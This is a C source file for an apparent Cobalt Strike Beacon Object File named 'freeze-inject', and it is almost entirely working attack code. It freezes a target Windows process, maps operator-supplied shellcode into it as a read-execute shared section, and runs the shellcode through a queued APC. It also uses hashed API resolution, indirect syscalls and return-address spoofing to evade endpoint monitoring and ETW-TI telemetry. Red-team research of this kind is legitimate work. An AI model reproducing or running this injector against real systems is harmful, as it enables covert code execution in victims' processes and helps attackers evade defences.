/*
 * freeze-inject -- NtCreateProcessStateChange temporal decoupling injection.
 *
 * Novel primitive chain discovered through original reverse engineering on
 * Windows 11 Pro Build 29716 (Win11+ only -- APIs absent on Win10):
 *
 *   1. NtCreateProcessStateChange -- undocumented process state change
 *      object for atomic process freeze.  Creation requires
 *      PROCESS_SET_INFORMATION (0x0200) on the target handle, NOT
 *      PROCESS_SUSPEND_RESUME (different from NtSuspendProcess).
 *      State change DesiredAccess: bit 0 (0x01) for suspend/resume.
 *
 *   2. NtChangeProcessState(action=0) atomically freezes all threads.
 *      Requires PROCESS_SUSPEND_RESUME (0x0800) on the target handle.
 *
 *   3. Reference-counted auto-resume -- target unfreezes only when ALL
 *      state change handles close.  Handle is duplicable to any process,
 *      enabling a dead-man's-switch pattern.
 *
 *   4. Pagefile-backed shared section with RW local / RX remote views.
 *      Strict W^X: no page is ever simultaneously writable + executable.
 *      Avoids ALLOCVM_REMOTE, WRITEVM_REMOTE, PROTECTEXECVM ETW-TI.
 *
 *   5. APC delivery on frozen thread -- NtQueueApcThread while target
 *      is frozen.  APC fires when target resumes via handle close.
 *
 * Access mask discovery (confirmed by binary search on live system):
 *   NtGetNextThread:            PROCESS_QUERY_INFORMATION(0x0400)
 *   NtCreateProcessStateChange: PROCESS_SET_INFORMATION  (0x0200)
 *   NtChangeProcessState:       PROCESS_SUSPEND_RESUME   (0x0800)
 *   NtMapViewOfSection remote:  PROCESS_VM_OPERATION      (0x0008)
 *   Combined single handle:     0x0E08
 *
 * Args (operator):
 *   1. int:  target PID
 *   2. b:    raw x64 shellcode
 *
 * Target must have a thread in an alertable wait (SleepEx, WaitForSingleObjectEx,
 * MsgWaitForMultipleObjectsEx, etc.) for APC delivery.
 *
 * x64 only.  Windows 11 Build 22621+ required.
 * Authorized red-team / security-research use only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

/* Pull NTSTATUS definition. */
#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * DFR -- no DFR symbols needed.  All NT APIs resolved at runtime via
 * PEB walk + DJB2 hash.  No KERNEL32$, NTDLL$, or other DFR imports.
 * ====================================================================== */

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* ======================================================================
 * NT structures for NtOpenProcess / NtGetNextThread
 * ====================================================================== */

typedef struct _CLIENT_ID_T {
    HANDLE UniqueProcess;
    HANDLE UniqueThread;
} CLIENT_ID_T;

typedef struct _OBJECT_ATTRIBUTES_T {
    ULONG  Length;
    HANDLE RootDirectory;
    PVOID  ObjectName;
    ULONG  Attributes;
    PVOID  SecurityDescriptor;
    PVOID  SecurityQualityOfService;
} OBJECT_ATTRIBUTES_T;

/* ======================================================================
 * Constants
 * ====================================================================== */

/* Process access mask for the full chain (confirmed by binary search):
 *   PROCESS_VM_OPERATION     (0x0008) -- NtMapViewOfSection (remote)
 *   PROCESS_SET_INFORMATION  (0x0200) -- NtCreateProcessStateChange
 *   PROCESS_QUERY_INFORMATION(0x0400) -- NtGetNextThread
 *   PROCESS_SUSPEND_RESUME   (0x0800) -- NtChangeProcessState
 */
#define PROC_ACCESS_MASK    0x0E08u

/* Thread access for APC delivery. */
#define THREAD_SET_CTX      0x0010u  /* THREAD_SET_CONTEXT */

/* State change object DesiredAccess: bit 0 required for suspend/resume. */
#define SC_ACCESS           0x01u

/* State change actions. */
#define SC_ACTION_SUSPEND   0u
#define SC_ACTION_RESUME    1u

/* Section and mapping constants. */
#define SECTION_SIZE        0x10000u  /* 64 KB (allocation granularity) */
#define SEC_MAP_RWX         (SECTION_MAP_WRITE | SECTION_MAP_READ | SECTION_MAP_EXECUTE)

#ifndef SEC_COMMIT
#define SEC_COMMIT          0x08000000u
#endif

/* Non-zero global -- stability rule 1.  Volatile for cli4bofs EAX. */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers (no CRT dependency)
 * ====================================================================== */

/* Byte-by-byte copy -- prevents compiler from emitting memcpy call. */
static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

/* Byte-by-byte zero fill. */
static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    /* ---- Local variables -------------------------------------------- */
    datap               parser;
    int                 targetPid = 0;
    char               *shellcode = NULL;
    int                 scLen     = 0;

    PVOID               ntdll_base = NULL;

    /* Syscall entries */
    SC_ENTRY            sc_NtOpenProcess;
    SC_ENTRY            sc_NtGetNextThread;
    SC_ENTRY            sc_NtCreateProcessStateChange;
    SC_ENTRY            sc_NtChangeProcessState;
    SC_ENTRY            sc_NtCreateSection;
    SC_ENTRY            sc_NtMapViewOfSection;
    SC_ENTRY            sc_NtUnmapViewOfSection;
    SC_ENTRY            sc_NtQueueApcThread;
    SC_ENTRY            sc_NtClose;

    /* Handles */
    HANDLE              hProc     = NULL;
    HANDLE              hThread   = NULL;
    HANDLE              hSC       = NULL;
    HANDLE              hSection  = NULL;
    PVOID               localView = NULL;
    PVOID               remoteView = NULL;
    SIZE_T              viewSize  = 0;
    LARGE_INTEGER       secSize;
    NTSTATUS            st;

    /* NtOpenProcess structures */
    OBJECT_ATTRIBUTES_T oa;
    CLIENT_ID_T         cid;

    /* ---- Parse operator arguments ----------------------------------- */
    BeaconDataParse(&parser, args, len);
    targetPid = BeaconDataInt(&parser);
    shellcode = BeaconDataExtract(&parser, &scLen);

    if (targetPid <= 0 || !shellcode || scLen <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "bad args");
        g_init = 0; return;
    }
    if ((SIZE_T)scLen > SECTION_SIZE) {
        BeaconPrintf(CALLBACK_ERROR, "payload too large: %d", scLen);
        g_init = 0; return;
    }

    /* ---- Module resolution (PEB walk, zero strings) ----------------- */
    ntdll_base = resolve_module(H_NTDLL_DLL);
    if (!ntdll_base) {
        BeaconPrintf(CALLBACK_ERROR, "module resolve failed");
        g_init = 0; return;
    }

    /* ---- NT API resolution (SSN + function address) ----------------- */
    if (!sc_resolve(ntdll_base, H_NtOpenProcess,              &sc_NtOpenProcess)              ||
        !sc_resolve(ntdll_base, H_NtGetNextThread,            &sc_NtGetNextThread)            ||
        !sc_resolve(ntdll_base, H_NtCreateProcessStateChange, &sc_NtCreateProcessStateChange) ||
        !sc_resolve(ntdll_base, H_NtChangeProcessState,       &sc_NtChangeProcessState)       ||
        !sc_resolve(ntdll_base, H_NtCreateSection,            &sc_NtCreateSection)            ||
        !sc_resolve(ntdll_base, H_NtMapViewOfSection,         &sc_NtMapViewOfSection)         ||
        !sc_resolve(ntdll_base, H_NtUnmapViewOfSection,       &sc_NtUnmapViewOfSection)       ||
        !sc_resolve(ntdll_base, H_NtQueueApcThread,           &sc_NtQueueApcThread)           ||
        !sc_resolve(ntdll_base, H_NtClose,                    &sc_NtClose)) {
        BeaconPrintf(CALLBACK_ERROR, "NT resolve failed (Win11+ required)");
        g_init = 0; return;
    }

    /* ---- Indirect syscall gadget ------------------------------------ */
    if (!sc_init_gadget(ntdll_base)) {
        BeaconPrintf(CALLBACK_ERROR, "gadget not found");
        g_init = 0; return;
    }

    /* ---- Return-address spoofing init ------------------------------- */
    init_spoof(sc_NtClose.fn_addr);

    /* ==================================================================
     * Step 1: Open target process
     *
     * Access mask 0x0E08 = PROCESS_VM_OPERATION | PROCESS_SET_INFORMATION
     *                    | PROCESS_QUERY_INFORMATION | PROCESS_SUSPEND_RESUME
     * Minimum mask for the full chain.
     * ================================================================== */

    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length = sizeof(oa);

    bof_zero((volatile BYTE *)&cid, sizeof(cid));
    cid.UniqueProcess = (HANDLE)(ULONG_PTR)targetPid;

    st = ISYSCALL4(&sc_NtOpenProcess, &hProc, PROC_ACCESS_MASK, &oa, &cid);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "op: 0x%08lx", (unsigned long)st);
        g_init = 0; return;
    }

    /* ==================================================================
     * Step 2: Get first thread handle (for APC delivery)
     *
     * NtGetNextThread(ProcessHandle, NULL, THREAD_SET_CONTEXT, 0, 0, &out)
     * Returns the first thread with the requested access.
     * ================================================================== */

    st = ISYSCALL6(&sc_NtGetNextThread,
                   hProc,
                   NULL,                /* PreviousThread (NULL = first)  */
                   THREAD_SET_CTX,      /* DesiredAccess                  */
                   0,                   /* HandleAttributes               */
                   0,                   /* Flags                          */
                   &hThread);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "nt: 0x%08lx", (unsigned long)st);
        goto fail_proc;
    }

    /* ==================================================================
     * Step 3: Create process state change object
     *
     * NtCreateProcessStateChange(&hSC, 0x01, NULL, hProc, 0)
     * Requires PROCESS_SET_INFORMATION on hProc (confirmed).
     * ================================================================== */

    st = ISYSCALL5(&sc_NtCreateProcessStateChange,
                   &hSC,
                   SC_ACCESS,           /* DesiredAccess (bit 0)          */
                   NULL,                /* ObjectAttributes               */
                   hProc,               /* ProcessHandle                  */
                   (ULONG_PTR)0);       /* Reserved                       */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "sc: 0x%08lx", (unsigned long)st);
        goto fail_thread;
    }

    /* ==================================================================
     * Step 4: Freeze target process (all threads atomically)
     *
     * NtChangeProcessState(hSC, hProc, 0 = Suspend, NULL, 0, 0)
     * Requires PROCESS_SUSPEND_RESUME on hProc.
     * ================================================================== */

    st = ISYSCALL6(&sc_NtChangeProcessState,
                   hSC,
                   hProc,
                   SC_ACTION_SUSPEND,   /* Action: Suspend                */
                   NULL,                /* ExtendedInformation            */
                   (SIZE_T)0,           /* ExtendedInformationLength      */
                   (ULONG_PTR)0);       /* Reserved                       */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "cs: 0x%08lx", (unsigned long)st);
        goto fail_sc;
    }

    /* ==================================================================
     * Step 5: Create pagefile-backed section
     *
     * MaximumProtection = PAGE_EXECUTE_READWRITE to support both RW
     * (local write) and RX (remote execute) views.  No single page is
     * ever simultaneously W+X (strict W^X).
     * ================================================================== */

    secSize.QuadPart = SECTION_SIZE;
    st = ISYSCALL7(&sc_NtCreateSection,
                   &hSection,
                   SEC_MAP_RWX,                 /* DesiredAccess           */
                   NULL,                        /* ObjectAttributes        */
                   &secSize,                    /* MaximumSize             */
                   PAGE_EXECUTE_READWRITE,      /* SectionPageProtection   */
                   SEC_COMMIT,                  /* AllocationAttributes    */
                   NULL);                       /* FileHandle (pagefile)   */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "s1: 0x%08lx", (unsigned long)st);
        goto fail_frozen;
    }

    /* ==================================================================
     * Step 6: Map RW view locally and write shellcode
     * ================================================================== */

    localView = NULL;
    viewSize  = SECTION_SIZE;
    st = ISYSCALL10(&sc_NtMapViewOfSection,
                    hSection,
                    (HANDLE)(LONG_PTR)-1,       /* NtCurrentProcess()      */
                    &localView,
                    0,                          /* ZeroBits                */
                    0,                          /* CommitSize              */
                    NULL,                       /* SectionOffset           */
                    &viewSize,
                    1,                          /* ViewShare               */
                    0,                          /* AllocationType          */
                    PAGE_READWRITE);            /* Win32Protect            */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "m1: 0x%08lx", (unsigned long)st);
        goto fail_section;
    }

    /* Write shellcode into the local RW view. */
    bof_cpy((volatile BYTE *)localView, (const BYTE *)shellcode, (SIZE_T)scLen);

    /* ==================================================================
     * Step 7: Unmap local RW view (W^X: destroy writable mapping first)
     * ================================================================== */

    st = ISYSCALL2(&sc_NtUnmapViewOfSection,
                   (HANDLE)(LONG_PTR)-1,        /* NtCurrentProcess()     */
                   localView);
    localView = NULL;
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "u1: 0x%08lx", (unsigned long)st);
        goto fail_section;
    }

    /* ==================================================================
     * Step 8: Map RX view into target process
     *
     * Requires PROCESS_VM_OPERATION (0x0008) on hProc.
     * ETW-TI MapViewRemote fires here (unavoidable, low priority).
     * ================================================================== */

    remoteView = NULL;
    viewSize   = SECTION_SIZE;
    st = ISYSCALL10(&sc_NtMapViewOfSection,
                    hSection,
                    hProc,                      /* target process          */
                    &remoteView,
                    0,                          /* ZeroBits                */
                    0,                          /* CommitSize              */
                    NULL,                       /* SectionOffset           */
                    &viewSize,
                    1,                          /* ViewShare               */
                    0,                          /* AllocationType          */
                    PAGE_EXECUTE_READ);         /* Win32Protect (RX only)  */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "m2: 0x%08lx", (unsigned long)st);
        goto fail_section;
    }

    /* ==================================================================
     * Step 9: Queue APC on target thread (while frozen)
     *
     * APC is queued but does not fire yet -- target is suspended via
     * state change object.  APC will fire when target resumes.
     * ETW-TI QueueApcThread (ID 4) fires here (unavoidable).
     * ================================================================== */

    st = ISYSCALL5(&sc_NtQueueApcThread,
                   hThread,
                   remoteView,                  /* APC routine address     */
                   NULL, NULL, NULL);           /* APC arguments (unused)  */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "qa: 0x%08lx", (unsigned long)st);
        goto fail_section;
    }

    /* ==================================================================
     * Step 10: Close state change handle -- triggers auto-resume
     *
     * When the LAST handle to the state change object closes, the
     * kernel auto-resumes the target.  Queued APC fires on resume.
     *
     * Temporal decoupling property: handle can be duplicated to another
     * process before closing here.  Target stays frozen until ALL copies
     * are closed.  At execution time, the injector has no live handle.
     * (Not implemented in this version -- see README for details.)
     * ================================================================== */

    ISYSCALL1(&sc_NtClose, hSC);
    hSC = NULL;

    /* ---- Success ---------------------------------------------------- */
    BeaconPrintf(CALLBACK_OUTPUT, "OK PID %lu", (unsigned long)targetPid);

    /* Cleanup remaining handles (mapping persists in target). */
    ISYSCALL1(&sc_NtClose, hSection);
    ISYSCALL1(&sc_NtClose, hThread);
    ISYSCALL1(&sc_NtClose, hProc);
    g_init = 0;
    return;

    /* ---- Cleanup paths ---------------------------------------------- */

fail_section:
    if (remoteView)
        ISYSCALL2(&sc_NtUnmapViewOfSection, hProc, remoteView);
    if (localView)
        ISYSCALL2(&sc_NtUnmapViewOfSection, (HANDLE)(LONG_PTR)-1, localView);
    if (hSection)
        ISYSCALL1(&sc_NtClose, hSection);

fail_frozen:
    /* Closing hSC auto-resumes the target (reference-counted).
     * This is intentional: we never leave the target frozen on error. */

fail_sc:
    if (hSC)
        ISYSCALL1(&sc_NtClose, hSC);

fail_thread:
    if (hThread)
        ISYSCALL1(&sc_NtClose, hThread);

fail_proc:
    if (hProc)
        ISYSCALL1(&sc_NtClose, hProc);

    g_init = 0;

#endif /* _WIN64 */
}
